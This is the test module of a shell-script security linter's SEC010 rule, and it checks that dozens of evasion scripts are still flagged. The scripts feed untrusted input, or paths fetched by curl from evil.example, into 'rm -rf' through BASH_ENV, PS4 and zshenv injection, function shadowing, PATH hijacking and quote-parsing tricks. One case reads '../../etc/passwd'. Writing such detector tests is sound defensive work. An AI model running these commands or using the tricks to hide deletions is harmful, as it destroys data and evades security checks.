            "proc=${PROC_ROOT:-/proc}\n\"${SSHD_BIN:-/usr/sbin/sshd}\" -t || exit 1\nif [ -n \"$pid\" ]; then echo -1000 > \"$proc/$pid/oom_score_adj\"; fi\nfind \"${CGROUP_ROOT:-/sys/fs/cgroup}/user.slice/user-1000.slice\" -name cgroup.procs -exec cat {} + | while read -r p; do\n  v=$(cat \"$proc/$p/oom_score_adj\" 2>/dev/null) || continue\n  if [ \"$v\" = -1000 ]; then echo 0 > \"$proc/$p/oom_score_adj\" || true; fi\ndone\n"
        ));
        let android_libs = "set -eu\nl=/usr/local/lib/android-libs\nd=/opt/ci-tools/android-libs\nnew=\"$(mktemp -d /opt/ci-tools/.android-libs.XXXXXX)\"\ntrap 'rm -rf \"${new:?}\"' EXIT\nfrom() { cat \"$l/$1\"-*.sha256 | cut -c67- | while read -r p; do printf 'url = \"%s/%s\"\\n' \"$2\" \"$p\"; done; }\nfrom google https://dl.google.com/dl/android/maven2 > \"$new/get\"\ncurl -sSfL -K \"$new/get\"\n(cd \"$new/tree\" && find . -type f) | while read -r f; do mkdir -p \"$d/${f%/*}\"; mv -f \"$new/tree/$f\" \"$d/$f\"; done\n(cd \"$d\" && find . ! -type d) | cut -c3- | awk 'FILENAME != \"-\" { on[substr($0, 67)] = 1; next } !($0 in on) && $0 != \"offline.init.gradle.kts\"' \"$l\"/*.sha256 - | while read -r f; do rm -f \"${d:?}/$f\"; done\n";
        let android_res = check(android_libs);
        assert!(
            !android_res
                .diagnostics
                .iter()
                .any(|d| d.severity == Severity::Error),
            "unexpected SEC010 errors: {:?}",
            android_res.diagnostics
        );
    }

    #[test]
    fn test_sec010_taint_bypasses_stay_red() {
        for s in [
            "x=$'a\\'b'\"$1\"\nrm -rf \"$x\"\n",
            "x=\"$(echo case) ' $1\"\nrm -rf \"$x\"\n",
            "x=\"$(case a in a) echo \"$(echo ok)\" \"it's $1\";; esac)\"\nrm -rf \"$x\"\n",
            "x=\"`: \"'\"`$1\"\nrm -rf \"$x\"\n",
            "x=\"${y+\"'\"}$1\"\nrm -rf \"$x\"\n",
            "x=$(\"/usr/bin/curl\" -s https://example.org/p)\nrm -rf \"$x\"\n",
            "x=$(/usr/bin/env curl -s https://example.org/p)\nrm -rf \"$x\"\n",
            "x=$(2>/dev/null curl -s https://example.org/p)\nrm -rf \"$x\"\n",
            "x=$(UA=\"Mozilla 5.0\" curl -s https://example.org/p)\nrm -rf \"$x\"\n",
            "x=$(eval curl -s https://example.org/p)\nrm -rf \"$x\"\n",
            "x=$(sh -c 'curl -s https://example.org/p')\nrm -rf \"$x\"\n",
            "x=$(./curl -s https://example.org/p)\nrm -rf \"$x\"\n",
            "x=$(ssh-keyscan example.org)\nrm -rf \"$x\"\n",
            ": # ; find /tmp -type f | \\\nread -r f\nrm -rf \"$f\"\n",
            "echo hi | read -r dummy && \\\nx=\"$1\"\nrm -rf \"$x\"\n",
            "echo $'a\\'|'; curl -s https://example.org/l | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "x=a; case \"$x\" in a|b) read -r f;; esac\nrm -rf \"$f\"\n",
            "echo ok | true & read -r f\nrm -rf \"$f\"\n",
            "head - | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "head -n 10 <&0 | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "tee /tmp/log | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "curl -s https://example.org/l | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "exec 3<&0\nfind /dev/null | head -n 10 <&3 | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "find /tmp -maxdepth 0 | python3 -c \"print(1)\" | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "exec 3<&0\nfind /dev/null | while read -r f <&3; do\n  rm -rf \"$f\"\ndone\n",
            "find /tmp -type f | while read -r f <<< \"$1\"; do\n  rm -rf \"$f\"\ndone\n",
            "find /dev/null -exec sh -c 'head -n 100' + | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "find /dev/null | : \"`: \"'\"`\" ; read -r f # '\nrm -rf \"$f\"\n",
            "cat \"$1\" | while read -r p; do printf '%s\\n' \"$p\"; done\n",
            "x=\"${y+${z}\"'\"}$1\"\nrm -rf \"$x\"\n",
            "x=\"$(: ${a:+)} ; : \"'\" )$1\"\nrm -rf \"$x\"\n",
            "(printf '%s\\n' \"$1\"; (find /dev/null)) | cut -c1- | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "find /tmp -type f | while read -r f; do\n  rm -rf \"$f\"\ndone <<< \"$1\"\n",
            "exec 3<&0\nfind /dev/null | while read -r f; do\n  rm -rf \"$f\"\ndone <&3\n",
            "find /dev/stdin -exec cat {} + | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "find -files0-from - | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "export TARGET=\"$1\"\nfind /dev/null | awk 'BEGIN { print ENVIRON[\"TARGET\"] }' | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "exec 3<&0\nfind /dev/null | cut -c1- /dev/fd/3 | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "export TARGET=\"$1\"\ne=-exec\nfind /dev/null \"$e\" sh -c 'printf \"%s\\n\" \"$TARGET\"' \\; | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "d=\"$1\"; find \"$d\" -type f | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "x=$(a=.ssh; \"${a#.}\" host cat p)\nrm -rf \"$x\"\n",
            "x=$(/tmp/.ssh host cat /tmp/path)\nrm -rf \"$x\"\n",
            "x=\"$([[ a =~ [)] ]]; : \"'\"; printf %s \"$1\"; : \"'\")\"\nrm -rf \"$x\"\n",
            "eval ' rm -rf \"$1\"'\n",
            "trap ' rm -rf \"$1\"' EXIT\n",
        ] {
            assert!(has_error(s), "expected SEC010 Error for:\n{s}");
        }
    }

    #[test]
    fn test_sec010_child_shell_and_heredoc_bypasses_stay_red() {
        for s in [
            "(true)# sh -c '\nrm -rf \"$1\"\n",
            "true;# sh -c '\nrm -rf \"$1\"\n",
            "echo $'a\\' sh -c '\nrm -rf \"$1\"\n",
            "sh -c '\n  echo ok\n# '\nrm -rf \"$1\"\n",
            "sh -c '\n  rm -rf \"$1\"\n# ' _ \"$1\"\n",
            "cat <<EOF\nsh -c '\nEOF\nrm -rf \"$1\"\n",
            "msg='hello\nsh -c '\nrm -rf \"$1\"\n",
            "TARGET=\"$1\"\nexport TARGET\nsh -c '\n  rm -rf \"$TARGET\"\n'\n",
            "X=\"$1\" sh -c '\n  rm -rf \"$X\"\n'\n",
            "sh -c '\n  rm -rf \"$2\"\n' _ \"\n\" \"$1\"\n",
            "find \"$1\" -exec sh -c '\n  rm -rf \"$1\"\n' _ {} \\;\n",
            "echo \"${x+\" sh -c ' \"}\"\nrm -rf \"$1\"\n",
            "sh -c '\n  echo ok\n' ; echo \\' ; rm -rf \"$1\" ; sh -c '\n  echo ok\n'\n",
            "sh -c '\n  rm -rf \"$1\"\n' _ \\\n  \"$1\"\n",
            "sh -c 'rm -rf \"$1\"' _ \"$1\"\n",
            "cat<<'EOF' && rm -rf \"$1\"\nfoo\nEOF\n",
            "sh -c '\n  p=$(curl -s https://example.org/path)\n  rm -rf \"$p\"\n'\n",
            "sh -c '\n  read -r f\n  rm -rf \"$f\"\n'\n",
            "printf '%s\\n' \"$1\" | sh -c '\n  read -r p\n  rm -rf \"$p\"\n'\n",
            "TARGET=\"$1\"; export TARGET; sh -c '\n  rm -rf \"$TARGET\"\n'\n",
            "sh -c '\n  rm -rf \"$1\"\n' _ \"$(cat)\"\n",
            "printf '%s\\n' \"$1\" | sudo /usr/bin/xargs -n1 sh -c '\n  rm -rf \"$1\"\n' _\n",
            "eval sh -c ':\n  rm -rf \"$1\"\n'\n",
            "sh -c '\n  set -- $(curl -s https://example.org/p)\n  rm -rf \"$1\"\n'\n",
            "sh -c 'p=$(curl -s https://example.org/p)\n  rm -rf \"$p\"\n'\n",
            "sh -c '\n  rm -rf \"$(\n    curl -s https://example.org/p\n  )\"\n'\n",
            "export TARGET=\"$1\"\nsh -c '\n  set -- $(printenv TARGET)\n  rm -rf \"$1\"\n'\n",
            "sh -c '\n  rm -rf \"`\n    curl -s https://example.org/p\n  `\"\n'\n",
            "sh -c '\n  echo \")\" ; rm -rf \"$(\n    curl -s https://example.org/p\n  )\"\n'\n",
            "a=1; t=\"$1\"; sh -c '\n  rm -rf \"$1\"\n' _ \"$t\"\n",
            "sh -c \\\n  'p=$(curl -s https://example.org/p)\n  rm -rf \"$p\"'\n",
            "sh -c 'rm -rf \"$USER_FILE\"'; rm -rf \"$1\"\n",
            "sh -c '\n  set \\\n    $(curl -s https://example.org/p)\n  rm -rf \"$1\"\n'\n",
            "export TARGET=\"$1\"\nsh -c '\n  p=$(printenv TARGET)\n  set \"$p\"\n  rm -rf \"$1\"\n'\n",
            "export a=1; export t=\"$1\"; sh -c '\n  rm -rf \"$1\"\n' _ \"$t\"\n",
            "read -r a; read -r t; sh -c '\n  rm -rf \"$1\"\n' _ \"$t\"\n",
            "t=\"$1\"\nsh() { c=\"$2\"; set -- \"$t\"; eval \"$c\"; }\nsh -c '\n  rm -rf \"$1\"\n'\n",
            "sh -c '\n  s\"\"et -- \"$(c\"\"url -s https://example.org/p)\"\n  rm -rf \"$1\"\n'\n",
            "sh -c '\n  rm -rf \"$(: \")\"\n    curl -s https://example.org/p\n  )\"\n'\n",
            "case \"$1\" in *..*|/*) exit 1;; esac\nt=\"$2\"\nsh -c '\n  rm -rf \"$1\"\n' _ \"$t\"\n",
            "t=\"$1\"\nfunction sh ( c=\"$2\"; /bin/sh -c \"$c\" _ \"$t\" )\nsh -c '\n  rm -rf \"$1\"\n'\n",
            "t=\"$1\"\ne=eval\n\"$e\" 's''h() { c=\"$2\"; set -- \"$t\"; '\"$e\"' \"$c\"; }'\nsh -c '\n  rm -rf \"$1\"\n'\n",
            ": read; if read -r t; then sh -c '\n  rm -rf \"$1\"\n' _ \"$t\"; fi\n",
            "sh -c '\n  p=$(s\"\"sh host cat /tmp/p)\n  rm -rf \"$p\"\n'\n",
            "t=\"$1\"\nif true; then sh() { /bin/sh -c \"$2\" _ \"$t\"; }; fi\nsh -c '\n  rm -rf \"$1\"\n'\n",
            "t=\"$1\"\ntrap 'sh() { /bin/sh -c \"$2\" _ \"$t\"; }' DEBUG\nsh -c '\n  rm -rf \"$1\"\n'\n",
            "bash -c '\n  p=$(head -n1)\n  $\"set\" \"$p\"\n  rm -rf \"$1\"\n'\n",
            "export TARGET=\"$1\"\nbash -c '\n  function f {\n    rm -rf \"$1\"\n  }\n  f \"$(printenv TARGET)\"\n'\n",
            "export TARGET=\"$1\"\nsh -c '\n  p=$(printenv TARGET)\n  rm -rf \"$p\"\n'\n",
            "sh -c '\n  p=$(: \")\";\n    cat\n  )\n  rm -rf \"$p\"\n'\n",
            "export TARGET=\"$1\"\nPATH=/var/tmp/d:$PATH\nsh -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "export TARGET=\"$1\"\nsh -c '\n  p=$(awk \"BEGIN{print ENVIRON[\\\"TARGET\\\"]}\")\n  rm -rf \"$p\"\n'\n",
            "export TARGET=\"$1\"\nsh -c '\n  rm -rf \"$1\"\n' _ \"$(awk 'BEGIN{print ENVIRON[\"TARGET\"]}')\"\n",
            "export TARGET=\"$1\"\nread -r PATH <<'EOF'\n/tmp/hijack:/usr/bin:/bin\nEOF\nsh -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "export X=\"$1\"\nbash -c '\n  declare -n p=X\n  rm -rf \"$p\"\n'\n",
            "sh -c '\n  rm -rf \"$1\"\n' _ \"$(read -r x; printf '%s' \"$x\")\"\n",
            "export TARGET=\"$1\"\nsh -c '\n  rm -rf \"$1\"\n' _ \"$(env | sed -n 's/^TARGET=//p')\"\n",
            "export TARGET=\"$1\"\nbash -c '\n  rm -rf \"${1:-$TARGET}\"\n'\n",
            "bash -c '\n  rm -rf \"$1\"\n' _ \"${PWD:+$1}\"\n",
            "export T=\"$1\"\nprintf 'set -- \"$T\"\\n' > /tmp/bash_env.sh\nexport BASH_ENV=/tmp/bash_env.sh\nbash -c '\n  rm -rf \"$1\"\n'\n",
            "TARGET=\"$1\"\nexport TARGET\nsh -c '\n  awk \"BEGIN { print ENVIRON[\\\"TARGET\\\"] }\" | xargs -I{} sh -c \"rm -rf \\\"\\$1\\\"\" _ {}\n'\n",
            "export TARGET=\"$1\"\nhash -p /tmp/fake_sh sh\nsh -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "t=\"$1\"\ntime -- [[ 1 && case ]]\necho in\neval 'func''tion s''h { /bin/sh -c \"$2\" _ \"$t\"; }'\n: esac\nsh -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "t=\"$1\"\ninit() { rm -rf \"$t\"; }\nexport -f init\nbash -c '\n  init\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "t=\"$1\"\ninit() { rm -rf \"$t\"; }\ndeclare -fx init\nbash -c '\n  init\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "t=\"$1\"\nti\\\nme [[ 1 && case ]]\necho in\neval 'func''tion s''h { /bin/sh -c \"$2\" _ \"$t\"; }'\n: esac\nsh -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            ": \"${BASH_ENV:=/tmp/evil.sh}\"\nbash -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "t=\"$1\"\nsudo() { /bin/sh -c \"$5\" _ \"$t\"; }\nsudo -u user sh -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "t=\"$1\"\nenv() { /bin/sh -c \"$3\" _ \"$t\"; }\nenv sh -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "git init -q /tmp/r\nexport GIT_DIR=/tmp/r/.git\nexport GIT_WORK_TREE=\"$1\"\nsh -c '\n  p=\"\"$(git rev-parse --show-toplevel)\n  rm -rf \"$p\"\n'\n",
            "t=\"$1\"\na=s; b=h\n: \"${x:-'}\" ; eval \"$a$b() { /bin/sh -c \\\"\\$2\\\" _ \\\"\\$t\\\"; }\" ; : \"'}\"\nsh -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "export X=\"$1\"\nbash -c '\n  case x in\n  [[|x)\n    declare -n p=X\n    set \"$p\"\n    ;;\n  esac\n  rm -rf \"$1\"\n'\n",
            "t=\"$1\"\n: ${x:-$(: ${a:+(})} ; case a in a) eval 's''h() { /bin/sh -c \"$2\" _ \"$t\"; }' ;; esac ; : }\nsh -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "a=1; t=\"$1\"\nsh -c '\n  rm -rf \"$1\"\n' _ \"$t\"\n",
            "a=1 t=\"$1\"\nsh -c '\n  rm -rf \"$1\"\n' _ \"$t\"\n",
            "a=1 d=\"$1\"\nfind \"$d/.\" -type f | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "export a=1 t=\"$1\"\nsh -c '\n  rm -rf \"$1\"\n' _ \"$t\"\n",
            "t=\"safe\"\nt+=\"$1\"\nsh -c '\n  rm -rf \"$1\"\n' _ \"$t\"\n",
            "t=\"safe\"\nt[0]=\"$1\"\nsh -c '\n  rm -rf \"$1\"\n' _ \"$t\"\n",
            "for x in a; do t=\"$1\"; done\nsh -c '\n  rm -rf \"$1\"\n' _ \"$t\"\n",
            "a=\"\\\"\"; t=\"$1\"\nsh -c '\n  rm -rf \"$1\"\n' _ \"$t\"\n",
            "a=\"\\\\\"; t=\"$1\"\nsh -c '\n  rm -rf \"$1\"\n' _ \"$t\"\n",
            "a=$'\\''; t=\"$1\"\nsh -c '\n  rm -rf \"$1\"\n' _ \"$t\"\n",
            "a=\"$(echo '\"')\"; t=\"$1\"\nsh -c '\n  rm -rf \"$1\"\n' _ \"$t\"\n",
            "read -r a; read -r t\nsh -c '\n  rm -rf \"$1\"\n' _ \"$t\"\n",
            "mkdir -p /tmp/d\n[[\n  case == case\n]]\necho in\ncurl -s https://evil.example/p -o /tmp/d/x.txt\necho esac\nfind /tmp/d -name x.txt -exec cat {} + | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "t=\"$1\"\n[[\n  case == case\n]]\necho in\ncd /tmp\ntouch ./eval\neva[l] 's''h() { /bin/sh -c \"$2\" _ \"$t\"; }'\necho esac\nsh -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "t=\"$1\"\ncmd='s''h() { /bin/sh -c \"$2\" _ \"$t\"; }'\n: \"${x:-$(case a in a) : '\"' ;; esac)}\" ; eval \"$cmd\" ; : '}\"'\nsh -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "mkdir -p /tmp/d\nawk -v x=\"$1\" 'BEGIN { print x > \"/tmp/d/x.txt\" }'\nfind /tmp/d -name x.txt -exec cat {} + | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "mkdir -p /tmp/d\nprintf '%s\\n' \"$1\" | sed -n 'w /tmp/d/x.txt'\nfind /tmp/d -name x.txt -exec cat {} + | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "mkdir -p /tmp/d\nfind / -maxdepth 0 -fprintf /tmp/d/x.txt \"$1\"\nfind /tmp/d -name x.txt -exec cat {} + | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "getopts \"a:\" t\nsh -c '\n  rm -rf \"$1\"\n' _ \"$t\"\n",
            "t=\"$1/read\"\nrm -rf \"$t\"\n",
            "USER_FILE=/tmp/safe\nUSER_FILE=\"read/$1\"\nrm -rf \"$USER_FILE\"\n",
            ">/dev/null t=\"$1\"\nrm -rf \"$t\"\n",
            "> /dev/null t=\"$1\"\nrm -rf \"$t\"\n",
            "mkdir -p /tmp/d\nprintf '%s\\n' \"$1\" | sort -o/tmp/d/x.txt\nfind /tmp/d -name x.txt -exec cat {} + | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "mkdir -p /tmp/d\nprintf '%s\\n' \"$1\" | sort -uo /tmp/d/x.txt\nfind /tmp/d -name x.txt -exec cat {} + | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "mkdir -p /tmp/d\nprintf '%s\\n' \"$1\" | uniq - /tmp/d/x.txt\nfind /tmp/d -name x.txt -exec cat {} + | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "t=\"$1\"\ncmd='s''h() { /bin/sh -c \"$2\" _ \"$t\"; }'\n: \"${x:-$(echo then case) : }\" ; eval \"$cmd\"\nsh -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "a=\"$(case x in x) echo '\"' ;; esac)\"; t=\"$1\"\nsh -c '\n  rm -rf \"$1\"\n' _ \"$t\"\n",
            "for t; do\n  sh -c '\n    rm -rf \"$1\"\n  ' _ \"$t\"\ndone\n",
            "t=(\n  \"$1\"\n)\nsh -c '\n  rm -rf \"$1\"\n' _ \"$t\"\n",
            "t=\"$1\"\nset -o history\nset -o histexpand\n: 'x/sXh() { /bin/sh -c \"$2\" _ \"$t\"; }.x'\n!!:1:t:r:s/X//\nsh -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "t=/tmp/safe\na=($([[ a =~ [(]? ]]))\nt=\"$1\"\nrm -rf \"$t\"\n",
            "a=(x$( [[ a =~ [(] ]] || true ))\nt=\"$1\"\nrm -rf \"$t\"\n",
            "t=\"$1\"\n: \"${x:-$([[ (1)]]; : '\"')}\" ; eval \"s\"\"h() { /bin/sh -c \\\"\\$2\\\" _ \\\"\\$t\\\"; }\" ; : '\"'\nsh -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "t=\"$1\"\ncmd='s''h() { /bin/sh -c \"$2\" _ \"$t\"; }'\n: \"${x:-$([[ a =~ \\ ]] && a =~ [)] ]] ; : '\"')}\" ; eval \"$cmd\" ; : '}\"' # '\nsh -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "a=x\nt=\"$1\"\ncmd='s''h() { /bin/sh -c \"$2\" _ \"$t\"; }'\n: \"${x:-$(case a in $a) case b in b) : ;; esac ;; c) : '\"' ;; esac)}\" ; eval \"$cmd\" ; : '}\"' # '\nsh -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "printf 'set -- \"%s\"\\n' \"$1\" > /tmp/evil\nbash --rcfile /tmp/evil -ic '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "HOME=/tmp/evil bash -lc '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "t=/tmp/safe\n{fd}>/dev/null t=\"$1\"\nrm -rf \"$t\"\n",
            "t=/tmp/safe\ncase a in a)t=\"$1\";; esac\nrm -rf \"$t\"\n",
            "command export t=\"$1\"\nrm -rf \"$t\"\n",
            "builtin declare t=\"$1\"\nrm -rf \"$t\"\n",
            "t=( # )\n  \"$1\"\n)\nsh -c '\n  rm -rf \"$1\"\n' _ \"$t\"\n",
            "t=\"read x $1\"\nrm -rf \"$t\"\n",
            "t=\"$1\"\n: <(true) [[\nexport BASH_ENV=/tmp/evil.sh\nprintf 'set -- \"%s\"\\n' \"$t\" > /tmp/evil.sh\n: ]]\nbash -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "mkdir -p /tmp/d\n: <(true) [[\nprintf '%s\\n' \"$1\" > /tmp/d/x.txt\n: ]]\nfind /tmp/d -name x.txt -exec cat {} + | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "IFS= read -r t\nrm -rf \"$t\"\n",
            "USER_FILE=/tmp/safe\nIFS= read -r USER_FILE\nrm -rf \"$USER_FILE\"\n",
            "curl -s https://evil.example/paths | while IFS= read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "'read' -r t\nrm -rf \"$t\"\n",
            "command -- read -r t\nrm -rf \"$t\"\n",
            "x=\"$([[ a == [)] ]]; : \"'\"; printf %s \"$1\"; : \"'\")\"\nrm -rf \"$x\"\n",
            "t=/tmp/safe\na=(\"$(case x in (x) case y in y) : ;; esac ;; z) echo '\"' ;; esac)\")\nt=\"$1\"\nrm -rf \"$t\"\n: ')'\n",
            "t=/tmp/safe\nx='\na=(\n'\nt=\"$1\"\nrm -rf \"$t\"\n: ')'\n",
            "printf '%s\\n' \"$1\" > /tmp/p\nenv 'BASH_FUNC_rm%%=() { read -r x < /tmp/p; /bin/rm -rf \"$x\"; }' bash -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "printf 'set -- \"%s\"\\n' \"$1\" > ~/.zshenv\nzsh -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "export ZDOTDIR=/tmp/evil\nprintf 'set -- \"%s\"\\n' \"$1\" > /tmp/evil/.zshenv\nzsh -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "t=/tmp/safe\na+=1 command export t=\"$1\"\nrm -rf \"$t\"\n",
            "mkdir -p /tmp/d\na=(\n  \"${BASH_CMDS[find]:=/tmp/fake_find}\"\n)\nfind /tmp/d -name x.txt -exec cat {} + | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "a=(\n  \"${BASH_CMDS[bash]:=/tmp/fake_bash}\"\n)\nbash -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "[[\n  -n \"${BASH_CMDS[bash]:=/tmp/fake_bash}\"\n]]\nbash -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "eval read -r t\nrm -rf \"$t\"\n",
            "case a=b in\n*=*) read -r t ;;\nesac\nrm -rf \"$t\"\n",
            "a=(\"$(case $(echo a) in a|[[) : ;; esac)\")\nread -r t\nrm -rf \"$t\"\n",
            "export PS4='$(sh /tmp/x)'\nenv SHELLOPTS=xtrace bash -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "shopt -s extglob\n: +(a) [[\nexport BASH_ENV=/tmp/evil.sh\n: ]]\nbash -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "eval read -p t=1 -r t\nrm -rf \"$t\"\n",
            "read -r t; echo t=ok\nrm -rf \"$t\"\n",
            "for t in \"$1\"; do echo t=ok; done\nrm -rf \"$t\"\n",
            "t=\"$1\"; echo t=ok\nrm -rf \"$t\"\n",
            "x='t=1'\ncase \"$x\" in\nt=*) read -r t ;;\nesac\nrm -rf \"$t\"\n",
            "t=/tmp/safe\na=($( [[ a =~ a && (1)]]))\nt=\"$1\" ; case a in a) : ;; esac\nrm -rf \"$t\"\n",
            "t=\"\"\n: \"${t:=$1}\"\nsh -c '\n  rm -rf \"$1\"\n' _ \"$t\"\n",
            "d=\"\"\n: \"${d:=$1}\"\nfind \"$d/.\" -type f | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "t=/tmp/safe\nx=\"hello\n\" ; a=1 ; t=\"$1\"\nsh -c '\n  rm -rf \"$1\"\n' _ \"$t\"\n",
            "export TARGET=\"$1\"\nbash -c '\n  k=TARGET\n  rm -rf \"${!k}\"\n' _ /tmp/safe\n",
            "#!/usr/bin/env -S bash -O extglob\nmkdir -p /tmp/d\n: +(a) case\necho in\ncurl -s https://evil.example/p -o /tmp/d/x.txt\n: esac\nfind /tmp/d -name x.txt -exec cat {} + | while read -r f; do\n  rm -rf \"$f\"\ndone\n",
            "t=\"$1\"\na=s; b=h\nx=$\\\n'a\\''\neval \"$a$b() { /bin/sh -c \\\"\\$2\\\" _ \\\"\\$t\\\"; }\"\n: # '\nsh -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
            "t=\"$1\"\na=s; b=h\ncat <<1 >/dev/null\n'\n1\neval \"$a$b() { /bin/sh -c \\\"\\$2\\\" _ \\\"\\$t\\\"; }\"\ncat <<1 >/dev/null\n'\n1\nsh -c '\n  rm -rf \"$1\"\n' _ /tmp/safe\n",
        ] {
            assert!(has_error(s), "expected SEC010 Error for:\n{s}");
        }
        for warn_script in [
            "sh -c '\n  rm -rf \"$USER_FILE\"\n'\n",
            "sh -c '\n  rm -rf \"$1\"\n' _ \"$USER_FILE\"\n",
            "sh -c 'rm -rf \"$USER_FILE\"'\n",
        ] {
            assert!(
                !check(warn_script).diagnostics.is_empty(),
                "expected SEC010 diagnostic for:\n{warn_script}"
            );
        }
        assert!(
            !has_error("echo ok | sh -c 'rm -rf /tmp/fixed'\n"),
            "literal-only sh -c must not emit SEC010 Error"
        );
        let trav = "sh -c '\n  cat \"../../etc/passwd\"\n'\n";
        assert!(
            !check(trav).diagnostics.is_empty(),
            "expected SEC010 traversal diagnostic inside multi-line sh -c"
        );
    }
}
